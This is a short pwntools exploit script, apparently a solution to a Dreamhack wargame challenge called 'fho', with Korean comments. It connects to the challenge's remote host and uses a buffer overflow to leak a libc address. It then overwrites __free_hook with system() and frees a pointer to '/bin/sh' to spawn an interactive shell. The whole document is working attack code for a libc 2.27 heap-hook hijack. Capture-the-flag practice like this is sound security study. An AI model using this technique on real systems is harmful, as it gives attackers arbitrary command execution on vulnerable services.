from pwn import *

#p = process('./fho')
p = remote("host3.dreamhack.games", 9780)
# 문제에서 제공한 libc 파일 로드
libc = ELF('./libc-2.27.so')

# Leak 단계
p.sendafter(b"Buf: ", b'A' * 0x48)
p.recvuntil(b'A' * 0x48)
libc_leak = u64(p.recv(6).ljust(8, b'\x00'))

libc_base = libc_leak - (libc.symbols['__libc_start_main'] + 231)

free_hook = libc_base + libc.symbols['__free_hook']
system = libc_base + libc.symbols['system']
binsh = libc_base + next(libc.search(b"/bin/sh"))

log.info(f"Libc base: {hex(libc_base)}")
log.info(f"__free_hook: {hex(free_hook)}")

# [2] Write & [3] Free
p.sendlineafter(b"To write: ", str(free_hook))
p.sendlineafter(b"With: ", str(system))
p.sendlineafter(b"To free: ", str(binsh))

p.interactive()
